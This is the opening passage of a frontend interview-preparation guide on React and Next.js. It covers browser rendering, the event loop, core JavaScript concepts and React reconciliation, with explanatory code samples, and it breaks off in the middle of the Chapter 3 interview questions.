# Real-World Frontend Engineering
### React + Next.js In Depth: Internals, Performance, Security, Machine Coding & System Design


# How to Use This Guide

This is the frontend companion to *Real-World Backend Engineering*. It is for you if:

- You can build a React app with `useState`, `useEffect`, props and maybe React Router, and
- You get stuck when an interviewer asks **"why does this re-render?"**, **"what happens between `setState` and the pixel changing?"**, **"how would you make this list of 50,000 rows fast?"**, **"where do you store the JWT and why?"** or **"build an autocomplete in 45 minutes"**.

Every chapter follows the same structure:

1. **The real-world problem**: what goes wrong in production when you don't know this.
2. **The core idea in simple words**, with an analogy.
3. **How it works inside**, with diagrams.
4. **Code** (React 19 + TypeScript-flavoured JavaScript, Next.js App Router), with comments that explain *why*.
5. **Best practices** that real teams follow.
6. **Common mistakes** that freshers make.
7. **Security angle**, where one exists.
8. **Interview follow-ups**: the "grilling" questions, with answers.

> **Tip:** Indian frontend interviews (Flipkart, Swiggy, Zomato, Razorpay, CRED, Atlassian, Microsoft IDC, PhonePe, Meesho, startups) usually have **four kinds of rounds**: (1) JavaScript fundamentals + polyfills, (2) a **machine coding** round (build a working UI in 60–90 minutes), (3) React/browser internals + performance, and (4) **frontend system design** for SDE-2+ or strong freshers. This guide has dedicated parts for each.

## Versions used

| Thing | Version assumed | Notes |
|---|---|---|
| React | 19.x (19.2 features noted) | Actions, `useActionState`, `useOptimistic`, `use`, `ref` as a prop, `<Activity>`, `useEffectEvent` |
| React Compiler | 1.0+ | Automatic memoization; we still teach manual memo because interviews ask it |
| Next.js | 15/16, App Router | Server Components, Server Actions, `"use cache"`, `proxy.ts` (was `middleware.ts`) |
| Data fetching | TanStack Query v5 | Server-state caching on the client |
| Client state | Zustand / Redux Toolkit | Both shown |
| Forms | React Hook Form + Zod | And native React 19 form actions |
| Testing | Vitest + React Testing Library + MSW + Playwright | |
| Build | Vite (React SPA), Turbopack (Next.js) | |

> **Framework APIs move fast.** Next.js in particular renames things between majors (for example `middleware.ts` → `proxy.ts` in v16, and the caching model changed in 15 and 16). The *concepts* in this guide are stable. Always check the official docs for the exact API name in the version your company uses, and **say that in interviews**: "In Next 14 this was X, in 15+ it changed to Y because...". That one sentence signals you actually work with the tool.

## The Big Picture: what happens from URL to interactive page

Keep this diagram in your head. Every chapter fits somewhere in it.

```
 User types shop.in/products/42 and presses Enter
        |
        v
 DNS -> TCP -> TLS -> HTTP request  (Networking: Ch 38 of the backend guide)
        |
        v
 +---------------------- SERVER / CDN ---------------------------+
 |  CDN edge: cached static HTML/JS/CSS/images? return fast      |
 |  Next.js server: proxy.ts (auth redirect, i18n)               |
 |    -> Server Components run, fetch data (cache!)              |
 |    -> HTML is STREAMED: shell first, slow parts later         |
 +---------------------------------------------------------------+
        |   HTML + RSC payload + <script> tags
        v
 +---------------------- BROWSER --------------------------------+
 |  1. Parse HTML -> DOM          (Ch 1: critical rendering path)|
 |  2. Parse CSS  -> CSSOM                                       |
 |  3. Layout -> Paint -> Composite  => first pixels (FCP, LCP)  |
 |  4. Download JS bundles (code-split chunks)  (Ch 16)          |
 |  5. HYDRATION: React attaches event handlers  (Ch 18)         |
 |      -> page becomes interactive                              |
 |  6. User clicks -> event -> setState -> RENDER -> COMMIT      |
 |      (Ch 3, 5, 13, 15: reconciliation, batching, transitions) |
 |  7. Client fetches more data with caching (Ch 11)             |
 |  8. INP measures how fast the UI answers that click (Ch 16)   |
 +---------------------------------------------------------------+
```

## Table of Contents

**Part A: Foundations (what React stands on)**

1. How the browser really works: critical rendering path, the event loop, reflow/repaint, compositing
2. JavaScript you must know cold for React: closures, references, equality, `this`, promises, modules
3. What React really is: virtual DOM, reconciliation, Fiber, render vs commit, keys

**Part B: Core React, in depth**

4. Components, JSX, props & composition
5. State: `useState`, batching, immutability, derived state, lifting state, colocation
6. Effects: `useEffect` properly, cleanup, race conditions, "You might not need an effect", `useLayoutEffect`, `useEffectEvent`
7. Refs & the DOM: `useRef`, ref as a prop, `useImperativeHandle`, callback refs, portals
8. State management architecture: Context, `useReducer`, Redux Toolkit, Zustand, server state vs client state vs URL state
9. Custom hooks & the Rules of Hooks (and *why* they exist)
10. Forms: controlled vs uncontrolled, React Hook Form + Zod, React 19 Actions, `useActionState`, `useOptimistic`
11. Data fetching: race conditions, AbortController, TanStack Query (caching, invalidation, optimistic updates, infinite scroll), Suspense & `use`
12. Routing: React Router, nested routes, protected routes, code splitting

**Part C: Performance**

13. Rendering performance: why components re-render, `memo`, `useMemo`, `useCallback`, React Compiler, the Profiler
14. Big lists: keys, virtualization, pagination vs infinite scroll
15. Concurrent React: transitions, `useDeferredValue`, Suspense, `<Activity>`
16. Web performance: Core Web Vitals (LCP, INP, CLS), bundles, code splitting, images, fonts, caching, measuring
17. Memory leaks & long-lived SPAs

**Part D: Next.js**

18. Rendering strategies: CSR, SSR, SSG, ISR, streaming, PPR, hydration (and hydration errors)
19. App Router & React Server Components: layouts, `"use client"` boundaries, serialization, composition patterns
20. Data, caching & mutations in Next.js: fetch caching, `"use cache"`, revalidation, Server Actions, Route Handlers, `proxy.ts`
21. Authentication & authorization in Next.js: cookies, sessions, JWT, the Data Access Layer, protecting Server Actions
22. Next.js performance & SEO: `next/image`, `next/font`, metadata, sitemaps, bundle analysis

**Part E: Frontend security**

23. Frontend security in depth: XSS in React, CSP with nonces, token storage, CSRF, clickjacking, open redirects, `postMessage`, third-party scripts, secrets in bundles, Server Action & RSC risks, supply chain

**Part F: Engineering quality**

24. TypeScript for React
25. Testing: Vitest, React Testing Library, MSW, Playwright
26. Styling at scale: CSS Modules, Tailwind, CSS-in-JS and Server Components
27. Accessibility (a11y): semantics, keyboard, focus, ARIA, accessible modals
28. Error handling & frontend observability: error boundaries, Sentry, RUM
29. Component architecture & design patterns: compound components, headless UI, render props, HOCs, folder structure, design systems
30. Browser APIs in real apps: WebSockets/SSE in React, IntersectionObserver, Web Workers, Service Workers/PWA, storage
31. Build tooling: bundlers, tree shaking, Vite vs webpack vs Turbopack, monorepos, micro-frontends, i18n

**Part G: Cracking the interviews**

32. JavaScript polyfills & output questions (the round before React)
33. Machine coding round: approach + full solutions (autocomplete, infinite scroll, nested comments, file explorer, OTP input, star rating, modal, tabs, pagination, progress bar, undo/redo...)
34. Frontend system design: the RADIO framework + worked designs (news feed, autocomplete, chat, e-commerce PDP)
35. Scenario-based debugging questions ("the page is slow", "stale data", "infinite loop", "hydration mismatch"...)
36. Interview question bank (120+)
37. Roadmap, capstone project & portfolio for Indian fresher frontend jobs

---


# Part A: Foundations

# Chapter 1: How the Browser Really Works

## 1.1 The real-world problem

A fresher builds a dashboard. On their laptop it's fine. On a ₹10,000 Android phone on 4G in Tier-2 India (which is *most of your users*), it shows a white screen for 4 seconds, then the page jumps around, and taps take half a second to respond. The cause is never "React is slow". It is almost always one of these: too much JavaScript blocking the main thread, render-blocking resources, layout thrashing, or images without dimensions. You can't fix what you can't explain, so start with the browser.

## 1.2 The core idea in simple words

The browser has **one main thread** per tab that does almost everything: parses HTML, runs your JavaScript, calculates styles, does layout, and paints. Think of it as **one cook in a kitchen**. If the cook is busy chopping onions (running a 300 ms JS function), nobody's order (a click) gets served until the onions are done. Everything about frontend performance comes back to: **keep the main thread free, and do less work per frame.**

A screen refreshes ~60 times per second, so one frame is **~16.7 ms**. If your work per frame exceeds that, frames are dropped and the user sees jank. A **long task** is any task over **50 ms**; those are what hurt responsiveness (INP).

## 1.3 The Critical Rendering Path (CRP)

What happens from HTML bytes to pixels:

```
 HTML bytes --> Tokenize --> DOM tree
                               \
 CSS bytes  --> CSSOM tree ----->  Render Tree (only visible nodes + their styles)
                                         |
                                         v
                                      LAYOUT  (a.k.a. reflow: compute x, y, width, height)
                                         |
                                         v
                                      PAINT   (fill pixels: text, colors, borders, shadows into layers)
                                         |
                                         v
                                    COMPOSITE (GPU stacks the layers in the right order)
                                         |
                                         v
                                      Pixels on screen
```

Key facts interviewers love:

- **CSS is render-blocking.** The browser won't paint until it has the CSSOM, because painting without styles would flash unstyled content (FOUC). That's why critical CSS is inlined and the rest is loaded later.
- **A plain `<script>` is parser-blocking.** When the HTML parser hits `<script src="app.js">`, it **stops building the DOM**, downloads the script, runs it, then continues. Why? Because the script might call `document.write` or read the DOM.
- **`defer` vs `async`:**

```
 <script>        : parse..STOP [download][execute] ..parse continues
 <script async>  : parse...........(download in parallel)[execute ASAP, pauses parser]..parse
 <script defer>  : parse.............................(downloaded in parallel)..DONE -> [execute in order]
 <script type="module"> : deferred by default
```

| Attribute | Blocks parsing while downloading? | When does it run? | Order kept? | Use for |
|---|---|---|---|---|
| none | Yes | Immediately | Yes | Almost never in `<head>` |
| `async` | No | As soon as downloaded | **No** | Independent scripts: analytics |
| `defer` | No | After HTML parsed, before `DOMContentLoaded` | Yes | Your app bundles |

- **`DOMContentLoaded`** fires when the DOM is built (deferred scripts done). **`load`** fires when *everything* (images, iframes) is loaded.
- **Preload scanner:** while the main parser is blocked, a secondary scanner looks ahead in the HTML and starts downloading images/scripts/CSS early. This is why resources discovered *only by JavaScript* (e.g. an image URL that React renders after fetching) are slow: the preload scanner can't see them. Fix: `<link rel="preload">`, or server-render the `<img>`.

## 1.4 Reflow, repaint, composite: the cost ladder

Changing a CSS property triggers some of the pipeline again:

| You change... | Triggers | Cost |
|---|---|---|
| `width`, `height`, `top`, `left`, `margin`, `font-size`, adding DOM nodes | Layout → Paint → Composite | Expensive (and can affect the whole page) |
| `color`, `background`, `box-shadow`, `visibility` | Paint → Composite | Medium |
| `transform`, `opacity` (on a promoted layer) | Composite only | Cheap, runs on the GPU/compositor thread |

That's why every animation guide says: **animate `transform` and `opacity`, not `left`/`top`/`width`.** The compositor thread can run those animations even while the main thread is busy.

### Layout thrashing (forced synchronous layout)

```js
// BAD: read-write-read-write in a loop. Every read of offsetHeight after a write
// FORCES the browser to run layout right now (synchronously) to give a correct answer.
const items = document.querySelectorAll('.item');
for (const el of items) {
  const h = el.offsetHeight;          // READ -> forces layout (because the previous iteration wrote)
  el.style.height = h * 2 + 'px';     // WRITE -> invalidates layout
}
// With 1,000 items that is ~1,000 layouts in one frame -> massive jank.

// GOOD: batch all reads, then all writes. Only ONE layout happens.
const heights = Array.from(items, (el) => el.offsetHeight);   // all reads
items.forEach((el, i) => { el.style.height = heights[i] * 2 + 'px'; });  // all writes
```

Properties that force layout when read: `offsetTop/Left/Width/Height`, `clientWidth`, `scrollTop`, `getBoundingClientRect()`, `getComputedStyle()`. In React you mostly hit this in `useLayoutEffect` when measuring elements, so measure once and batch.

## 1.5 The event loop (browser version)

JavaScript is single-threaded, so how does `setTimeout`, `fetch` and a click handler all "happen"? The event loop.

```
   +------------------ Call Stack (runs one thing at a time) ------------+
   |                                                                     |
   +---------------------------------------------------------------------+
        ^ pushes tasks when stack is empty
        |
   EVENT LOOP, one iteration:
     1. Take ONE task from the (macro)task queue and run it to completion
        (script, setTimeout callback, click event, message event, I/O)
     2. Run ALL microtasks until the microtask queue is empty
        (Promise .then/.catch/finally, await continuations, queueMicrotask, MutationObserver)
     3. If it's time for a frame (~every 16.7ms) and something changed:
          a. run requestAnimationFrame callbacks
          b. style -> layout -> paint -> composite
     4. (idle time) requestIdleCallback callbacks
     repeat
```

The classic output question:

```js
console.log('1 sync');
setTimeout(() => console.log('2 timeout (macrotask)'), 0);
Promise.resolve().then(() => console.log('3 microtask'));
queueMicrotask(() => console.log('4 microtask'));
requestAnimationFrame(() => console.log('5 rAF (before next paint)'));
(async () => {
  console.log('6 async fn body runs synchronously until the first await');
  await null;
  console.log('7 after await = microtask');
})();
console.log('8 sync');

// Output: 1, 6, 8, 3, 4, 7, 2, 5   (5 vs 2 can swap: rAF timing depends on frame scheduling,
// but microtasks ALWAYS run before the timeout. Say this nuance in interviews.)
```

**Why it matters for React:**

- A microtask loop that never ends (a promise that keeps scheduling promises) **starves rendering**: the page freezes even though "it's async".
- React's scheduler uses `MessageChannel` (a macrotask) to **yield** back to the browser between units of work, so the browser can paint and handle input. That's the basis of concurrent rendering (Chapter 15).
- A long synchronous `.map()` over 100,000 items inside render is a long task: no click can be handled until it finishes.

### Breaking up long tasks

```js
// Process a big array without freezing the UI: yield to the main thread every ~50ms.
async function processInChunks(items, processOne) {
  let lastYield = performance.now();
  for (const item of items) {
    processOne(item);
    if (performance.now() - lastYield > 50) {
      // scheduler.yield() (Chromium) gives the browser a chance to handle input & paint,
      // and puts us back at the FRONT of the queue. Fallback: a setTimeout(0) macrotask.
      if (globalThis.scheduler?.yield) await scheduler.yield();
      else await new Promise((r) => setTimeout(r, 0));
      lastYield = performance.now();
    }
  }
}
// For truly heavy CPU work (parsing a 50MB CSV, image processing): use a Web Worker (Ch 30).
```

## 1.6 Event propagation: capture, target, bubble

```
         window
           |   1. CAPTURE phase goes DOWN  (addEventListener(type, fn, { capture: true }))
         document
           |
         <ul>   <- event delegation: ONE listener here handles clicks on all <li>
           |
         <li>  <- 2. TARGET
           ^
           |   3. BUBBLE phase goes UP (default for addEventListener)
```

- `e.target` = the element actually clicked; `e.currentTarget` = the element the listener is on.
- `e.stopPropagation()` stops further propagation; `e.preventDefault()` stops the default browser action (form submit, link navigation). They are different things.
- **Event delegation**: attach one listener to a parent instead of 1,000 listeners to children. Saves memory, and works for children added later.
- **React uses delegation**: since React 17, React attaches its listeners to the **root container** (not `document`), and wraps native events in `SyntheticEvent` objects for cross-browser consistency. Your `onClick` on 1,000 rows does **not** create 1,000 native listeners.
- `{ passive: true }` on `touchstart`/`wheel` listeners tells the browser you won't call `preventDefault()`, so it can scroll immediately without waiting for your JS. Chrome makes these passive by default on window/document.

## 1.7 Best practices

- Put `<script defer>` (or modules) in `<head>`; inline only critical CSS.
- Animate only `transform`/`opacity`; use `will-change` sparingly (each promoted layer costs GPU memory).
- Never read layout inside a loop that writes styles.
- Keep any single task under 50 ms; chunk or move to a worker.
- Give images `width`/`height` (or `aspect-ratio`) so layout doesn't jump (CLS, Chapter 16).

## 1.8 Common mistakes

- Thinking `async/await` makes CPU work non-blocking. It doesn't. `await` only helps with *waiting* (I/O). A CPU loop after an `await` still blocks the main thread.
- Using `setTimeout(fn, 0)` and expecting it to run before promises. Microtasks always go first.
- Putting large libraries in the critical path "because they're cached". The first visit on a slow phone is your user's first impression.

## 1.9 Interview follow-ups

**Q: What's the difference between reflow and repaint?**
Reflow (layout) recomputes geometry (positions and sizes), and because geometry can cascade, it may affect many elements. Repaint redraws pixels without geometry changes (e.g. color). Reflow always implies repaint; repaint doesn't imply reflow. `transform`/`opacity` can skip both and just composite.

**Q: Why is CSS render-blocking but images aren't?**
Without CSS the browser would paint unstyled content and then repaint, causing a flash. Images don't affect the styles of other content (if you reserve their space), so the browser paints text first and fills images in later.

**Q: Microtask vs macrotask, and why does it matter?**
After each macrotask the engine drains the *entire* microtask queue before rendering or taking the next task. So promise callbacks run before timers and before paint. An infinite chain of microtasks blocks rendering forever; an infinite chain of `setTimeout`s doesn't, because the browser can render between them.

**Q: Where does React attach its event listeners and why?**
On the root container (React 17+), via delegation. That means fewer listeners, and multiple React roots/versions on one page don't fight over `document`. React then simulates capture/bubble through its own component tree, which is why events bubble through **portals** according to the React tree, not the DOM tree.

**Q: What is `requestAnimationFrame` for?**
Running visual updates right before the next paint, synced with the display refresh rate. It's paused in background tabs (saving battery), unlike `setTimeout`. Use it for JS-driven animations and for batching DOM reads/writes per frame.

---

# Chapter 2: JavaScript You Must Know Cold for React

React is "just JavaScript". Most React bugs are really JS bugs: stale closures, mutation, reference equality. Interviewers know this, so the first round in most Indian companies is pure JS.

## 2.1 Values vs references (the root of 50% of React bugs)

```js
// Primitives (string, number, boolean, null, undefined, bigint, symbol) are compared BY VALUE.
'a' === 'a';            // true

// Objects, arrays and functions are compared BY REFERENCE (are these the SAME object in memory?).
({}) === ({});          // false: two different objects
[1, 2] === [1, 2];      // false
(() => {}) === (() => {}); // false

const a = { n: 1 };
const b = a;            // b points to the SAME object
b.n = 2;
console.log(a.n);       // 2  <- mutation through another reference
```

**Why React cares:** React decides "did this change?" with `Object.is(old, new)`, which is a reference check for objects. So:

```js
// BUG: mutating state. Same reference -> React thinks nothing changed -> no re-render.
const [user, setUser] = useState({ name: 'Asha', tags: [] });
user.tags.push('admin');       // mutated in place
setUser(user);                 // Object.is(user, user) === true -> React BAILS OUT

// FIX: create a new object (and a new array for the nested change)
setUser((prev) => ({ ...prev, tags: [...prev.tags, 'admin'] }));
```

And the reverse problem: creating a **new** object/function on every render makes `memo`, `useEffect` deps and context values think something changed when it didn't (Chapter 13).

### Shallow vs deep copy

```js
const original = { name: 'Asha', address: { city: 'Pune' } };
const shallow = { ...original };          // top-level copied, address SHARED
shallow.address.city = 'Delhi';
console.log(original.address.city);       // 'Delhi' <- surprise!

const deep = structuredClone(original);   // built-in deep clone (handles Dates, Maps, cycles;
                                          // NOT functions or DOM nodes)
// JSON.parse(JSON.stringify(x)) is the old hack: loses Dates (become strings), undefined, Infinity, Map/Set.
```

In React you rarely deep-clone; you copy **only the path you change** ("structural sharing"), so unchanged parts keep their references and memoized children can skip re-rendering. Immer (used inside Redux Toolkit) does this for you.

## 2.2 Closures (and the stale closure bug)

A closure is a function plus the variables it "remembers" from where it was created.

```js
function makeCounter() {
  let count = 0;                 // private variable
  return () => ++count;          // this inner function closes over `count`
}
const next = makeCounter();
next(); next();                  // 1, 2  -> count lives on after makeCounter returned
```

**In React, every render is a new function call**, so every render has its *own* `props`, `state` and handlers that close over *that render's* values. That's correct behaviour, but it causes **stale closures**:

```jsx
function Timer() {
  const [count, setCount] = useState(0);

  useEffect(() => {
    const id = setInterval(() => {
      // BUG: this callback was created in the FIRST render, where count === 0.
      // It will forever compute 0 + 1 = 1.
      setCount(count + 1);
    }, 1000);
    return () => clearInterval(id);
  }, []);  // empty deps -> effect never re-runs -> callback never sees new count

  return <p>{count}</p>;   // shows 1 forever
}

// FIX 1: functional update. React passes the LATEST state; no closure over count needed.
setCount((c) => c + 1);

// FIX 2: list count in deps (the interval is recreated on every change: works, but wasteful here).
// FIX 3: keep the latest value in a ref, or use useEffectEvent (React 19.2) for "read latest, don't re-subscribe".
```

The classic `var` in a loop question is the same idea:

```js
for (var i = 0; i < 3; i++) setTimeout(() => console.log(i));  // 3 3 3: one shared `i` (function-scoped)
for (let i = 0; i < 3; i++) setTimeout(() => console.log(i));  // 0 1 2: a new `i` binding per iteration
```

## 2.3 `this`, arrow functions, `bind`

`this` is decided by **how a function is called**, not where it's written (except arrows):

| Call style | `this` |
|---|---|
| `obj.method()` | `obj` |
| `fn()` (plain call) | `undefined` in strict mode / modules (window in sloppy mode) |
| `fn.call(x)` / `fn.apply(x)` / `fn.bind(x)()` | `x` |
| `new Fn()` | the new object |
| Arrow function | `this` of the **enclosing scope** (lexical); cannot be rebound |

This is why old class components needed `this.handleClick = this.handleClick.bind(this)`: passing `onClick={this.handleClick}` detaches the method from the object. Function components and hooks removed this whole problem.

## 2.4 Truthiness and the `&&` rendering bug

```jsx
// BUG: when items.length is 0, `0 && <List/>` evaluates to 0, and React RENDERS the number 0.
{items.length && <List items={items} />}

// FIX: make the left side a real boolean
{items.length > 0 && <List items={items} />}
// or a ternary: {items.length ? <List items={items} /> : null}
```

Falsy values: `false, 0, -0, 0n, '', null, undefined, NaN`. React renders nothing for `false/null/undefined/true`, but **does render `0` and `NaN`** (they're numbers). `??` (nullish coalescing) only falls back for `null/undefined`, unlike `||`: `count ?? 10` keeps a `0`.

## 2.5 Promises and async/await (properly)

```js
// The 4 combinators. Interviews ask the differences AND to polyfill them (Chapter 32).
await Promise.all([a(), b()]);        // all succeed -> array of values; ANY rejects -> reject immediately (fail-fast)
await Promise.allSettled([a(), b()]); // waits for all; gives [{status:'fulfilled',value}|{status:'rejected',reason}]
await Promise.race([a(), timeout()]); // first to SETTLE (resolve OR reject) wins
await Promise.any([a(), b()]);        // first to RESOLVE wins; rejects only if ALL reject (AggregateError)

// Sequential vs parallel: a very common perf bug in data loading
const user = await getUser();         // 300ms
const orders = await getOrders();     // 300ms  -> total 600ms, but they don't depend on each other!
const [user2, orders2] = await Promise.all([getUser(), getOrders()]);  // ~300ms total

// Unhandled rejections: an async function that throws without a catch fires
// 'unhandledrejection' on window. Report it to your error tracker (Ch 28).
```

**`fetch` gotcha:** `fetch` only rejects on *network* failure. A 404 or 500 **resolves** successfully. You must check `res.ok`:

```js
async function getJSON(url, { signal } = {}) {
  const res = await fetch(url, { signal, credentials: 'include' }); // send cookies cross-origin if needed
  if (!res.ok) {
    // Build a useful error that carries the status, so UI can show "Not found" vs "Try again"
    const body = await res.text().catch(() => '');
    const err = new Error(`HTTP ${res.status}: ${body.slice(0, 200)}`);
    err.status = res.status;
    throw err;
  }
  return res.json();
}
```

## 2.6 Modules, tree shaking and side effects

- **ES modules** (`import/export`) are static, so bundlers can see what you use and drop the rest (**tree shaking**). CommonJS (`require`) is dynamic, which makes tree shaking much harder.
- `import _ from 'lodash'` pulls in the whole library; `import debounce from 'lodash/debounce'` (or `lodash-es`) pulls one function.
- A module with **side effects** (code that runs on import, like polyfills or CSS imports) can't be dropped. Libraries mark `"sideEffects": false` in `package.json` to allow aggressive shaking.
- `import()` (dynamic import) returns a promise and creates a **separate chunk**: the basis of code splitting (Chapter 16).

## 2.7 Debounce and throttle (you will be asked to write these)

```
 Keystrokes:  a  b  c  d  .......... e ........
 debounce(300): ......................fire(abcd)........fire(e)   -> waits for a PAUSE
 throttle(300): fire(a)....fire(d)....fire(e)                      -> at most once per window
```

- **Debounce**: search-as-you-type, auto-save, window resize "done" events.
- **Throttle**: scroll position tracking, mousemove, analytics pings.

Full implementations (with leading/trailing options and cancel) are in Chapter 32.

## 2.8 Other must-knows, briefly

- **Hoisting & TDZ:** `var` is hoisted and initialised as `undefined`; `let/const` are hoisted but in the *temporal dead zone* until their line runs (accessing them throws).
- **Prototypes:** `obj.__proto__ === Ctor.prototype`; method lookup walks the chain. Classes are syntax sugar over this.
- **Event loop:** see 1.5.
- **Garbage collection:** objects are freed when unreachable. Closures, global maps, timers and listeners keep things reachable, which is how leaks happen (Chapter 17).
- **`Object.is` vs `===`:** the same except `Object.is(NaN, NaN)` is true and `Object.is(0, -0)` is false.
- **Optional chaining** `a?.b?.()` and **nullish** `??` are everywhere in real code.

## 2.9 Interview follow-ups

**Q: Why does React require immutable updates?**
React (and `memo`, selectors, effects) detect change by **reference** (`Object.is`). Mutating keeps the same reference, so React may skip the re-render, and memoized children/effects won't notice either. Immutable updates also enable cheap change detection (compare one pointer instead of deep-comparing), time-travel debugging, and safe concurrent rendering, where React may render a tree, throw it away, and render again; mutation during render would corrupt that.

**Q: What is a stale closure? Give a React example and two fixes.**
A function that captured variables from an old render and keeps using those old values. Example: a `setInterval` in a `useEffect(..., [])` that reads `count`. Fixes: a functional updater `setCount(c => c + 1)`; add `count` to deps; or store the latest value in a ref / use `useEffectEvent`.

**Q: Does `await` inside a loop run in parallel?**
No. `for (...) await x()` is sequential. Use `Promise.all(items.map(x))` for parallel, or a concurrency limiter (`p-limit`) to run N at a time so you don't open 500 requests at once.

**Q: Why might `{list.length && <List/>}` show a "0"?**
`&&` returns the left operand when it's falsy, and `0` is a renderable number. Use `list.length > 0 &&`.

---

# Chapter 3: What React Really Is

## 3.1 The real-world problem

Before React, UIs were built with jQuery: "when X happens, find element Y, change its text, hide Z, add a class to W". With 50 interactions this becomes impossible to reason about: the DOM *is* the state, and every handler must know every other handler's effects. Bugs come from forgetting one manual update.

## 3.2 The core idea: UI = f(state)

React's idea is **declarative UI**: you describe *what the UI should look like for a given state*, and React figures out *how* to change the DOM to get there.

```
         state  ------->  your component function  ------->  description of UI (React elements)
   (data that changes)       (pure-ish function)                         |
                                                                         v
                                                           React diffs it with the previous one
                                                                         |
                                                                         v
                                                          minimal DOM operations (commit)
```

Analogy: you tell a GPS your **destination** (declarative), not each turn (imperative). When the road changes (state), it recalculates the route for you.

## 3.3 JSX is just function calls

```jsx
const el = <Button variant="primary" onClick={save}>Save</Button>;

// compiles (new JSX transform, React 17+) to roughly:
import { jsx as _jsx } from 'react/jsx-runtime';
const el2 = _jsx(Button, { variant: 'primary', onClick: save, children: 'Save' });

// which returns a plain object, a "React element":
// { $$typeof: Symbol(react.transitional.element), type: Button,
//   props: { variant: 'primary', onClick: save, children: 'Save' }, key: null }
```

A **React element** is a cheap, immutable *description*. A **component** is the function that returns elements. A **DOM node** is the real browser object. Creating elements is cheap; touching the DOM is expensive. That's the whole reason for the next section.

> The `$$typeof` Symbol is a **security feature**: JSON can't contain Symbols, so if an attacker makes your server return a JSON object that looks like a React element (`{type:'script', props:{...}}`), React refuses to render it. More in Chapter 23.

## 3.4 Virtual DOM and reconciliation

"Virtual DOM" = the tree of React elements (more precisely, React's internal **Fiber tree**). On every update React builds a new element tree and **diffs** it against the old one. That diffing is called **reconciliation**.

A perfect tree diff is O(n³), too slow. React uses an **O(n) heuristic** based on two assumptions:

1. **Different element types produce different trees.** If `<div>` becomes `<section>`, or `<ProfileA>` becomes `<ProfileB>`, React **destroys the whole subtree** (unmounts, loses state) and builds a new one. It doesn't try to match children.
2. **Keys identify children across renders.** In a list, `key` tells React "this item is the same item as before" even if it moved.

```
 Before:                         After:
 <ul>                            <ul>
   <li key="a">Asha</li>           <li key="c">Chetan</li>   <- new, inserted at top
   <li key="b">Bilal</li>          <li key="a">Asha</li>     <- same key: MOVED, state kept
 </ul>                             <li key="b">Bilal</li>
                                 </ul>
 With keys: 1 insertion.   With index as key: React thinks item 0 changed Asha->Chetan,
                           item 1 changed Bilal->Asha, and item 2 (Bilal) is new: 2 updates + 1 insert,
                           AND any internal state (an input's text, a checkbox) stays at the OLD POSITION.
```

### Why `key={index}` is a bug, concretely

```jsx
function TodoList() {
  const [todos, setTodos] = useState([{ id: 'x1', text: 'Buy milk' }, { id: 'x2', text: 'Call mom' }]);
  const addTop = () => setTodos((t) => [{ id: crypto.randomUUID(), text: 'New' }, ...t]);
  return (
    <>
      <button onClick={addTop}>Add on top</button>
      {todos.map((t, i) => (
        // BUG with key={i}: each row has an uncontrolled <input> (its own DOM state).
        // Type "note" in row 0 ("Buy milk"), then click Add on top:
        // the "note" text stays in row 0, which is now "New". The state is attached to the
        // POSITION, not the item.
        <div key={t.id /* correct: stable, unique id from the data */}>
          {t.text} <input placeholder="note" />
        </div>
      ))}
    </>
  );
}
```

Index keys are fine **only** if the list is static, never reordered/filtered, and items have no state. Also never use `Math.random()` as a key: every render gets new keys, so every item is destroyed and recreated each time (slow, and it loses focus/state).

### Keys as a reset tool

Because a new key means "different component", you can **reset** a component's state on purpose:

```jsx
// When the user switches profile, we want the form state cleared. Changing the key remounts it.
<EditProfileForm key={userId} userId={userId} />
```

This is a legit, idiomatic technique, and much better than a `useEffect` that resets state when `userId` changes (Chapter 6).

### Component identity bug: defining components inside components

```jsx
function Parent() {
  // BUG: Child is a NEW function on every Parent render, so its "type" is different each time.
  // Rule 1 kicks in: React unmounts the old Child and mounts a new one. Input focus and state
  // are lost on every keystroke in the parent.
  const Child = () => <input />;
  return <Child />;
}
// FIX: define components at module top level.
```

## 3.5 Fiber: render phase vs commit phase

Since React 16 the reconciler is called **Fiber**. A *fiber* is a JS object per component instance holding its type, props, state (the hooks linked list), and pointers to child/sibling/parent. React keeps **two trees**: `current` (what's on screen) and `workInProgress` (being built). When done, it swaps pointers ("double buffering").

```
  setState / new props
        |
        v
 +-------------- RENDER PHASE (pure, interruptible) ----------------+
 |  Call your components, build the workInProgress fiber tree,      |
 |  diff against current, collect a list of changes ("effects").    |
 |  - Can be PAUSED, RESUMED, RESTARTED or THROWN AWAY (concurrent) |
 |  - Must have NO side effects (no DOM writes, no fetch, no subs)  |
 +------------------------------------------------------------------+
        |
        v
 +-------------- COMMIT PHASE (synchronous, can't be interrupted) --+
 |  1. Before mutation  (getSnapshotBeforeUpdate)                   |
 |  2. Mutation: apply DOM inserts/updates/deletes, attach refs     |
 |  3. Layout: run useLayoutEffect, componentDidMount/Update        |
 +------------------------------------------------------------------+
        |
        v   browser paints
 useEffect callbacks run (after paint, asynchronously)
```

**Why the split matters:**

- Because render can be thrown away and redone, **render must be pure**. If you `fetch()` or mutate a global during render, it may happen 2–3 times. That's why **StrictMode double-invokes** components and effects in development: to catch impure code.
- Because commit is atomic, the user never sees a half-updated UI.
- Fiber can break rendering into small units and **yield** to the browser between them (Chapter 15). The old "stack reconciler" couldn't stop once it started.

**"Render" doesn't mean "DOM update".** A component re-rendering only means its function ran. If the output is identical, React commits nothing. That's why re-renders are usually cheap, and why you shouldn't panic about them without measuring.

## 3.6 When does a component re-render?

A component re-renders when:

1. **Its state changes** (`setState` with a value that's not `Object.is`-equal to the current one).
2. **Its parent re-renders** (by default, *all* children re-render, whether or not props changed!).
3. **A context it consumes changes** value.
4. (A hook it uses, like a store subscription, triggers an update.)

**Props changing is not a cause on its own.** Props change *because* the parent re-rendered. The parent re-rendering is the cause. `React.memo` is what makes a child check "did my props actually change?" (Chapter 13).

## 3.7 React DOM vs React Native vs renderers

React core (`react`) knows about components, hooks and elements. **Renderers** (`react-dom`, `react-native`, `react-three-fiber`, `ink` for CLIs) take reconciliation results and apply them to a host environment. That's why the same mental model works for web, mobile and even PDFs.

## 3.8 Interview follow-ups

**Q: Is the virtual DOM faster than the real DOM?**
Not inherently. Direct, hand-optimized DOM code is faster. The VDOM's value is that it makes declarative programming *fast enough* with a consistent model, by batching and minimising DOM writes. Frameworks like Svelte and Solid skip the VDOM with compile-time or fine-grained reactivity. A good answer: "VDOM trades some overhead for a simple model; React's real performance work is in scheduling and avoiding unnecessary renders."

**Q: Explain reconciliation and the two heuristics.**
Diff the new element tree against the previous one in O(n): (1) different type → replace the subtree; (2) keys match children across renders. Same type at the same position → keep the instance/DOM node and update props.

**Q: What happens if two siblings have the same key?**
